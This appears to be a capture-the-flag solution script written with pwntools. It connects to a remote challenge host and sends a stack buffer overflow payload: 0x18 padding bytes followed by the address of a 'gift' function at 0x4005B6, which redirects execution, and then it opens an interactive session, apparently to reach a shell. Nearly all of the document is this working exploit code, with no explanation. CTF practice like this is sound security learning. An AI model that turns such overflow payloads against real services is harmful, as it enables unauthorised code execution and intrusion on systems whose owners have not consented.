from pwn import *
context(log_level = 'debug')
q = remote('node4.anna.nssnode.cn', 27786)
# gift	.text	00000000004005B6	00000020	00000008		R	.	.	.	.	.	B	.	.	.

payload = b'a' * (0x10 + 0x8) + p64(0x4005B6)
q.sendline(payload)
q.interactive()

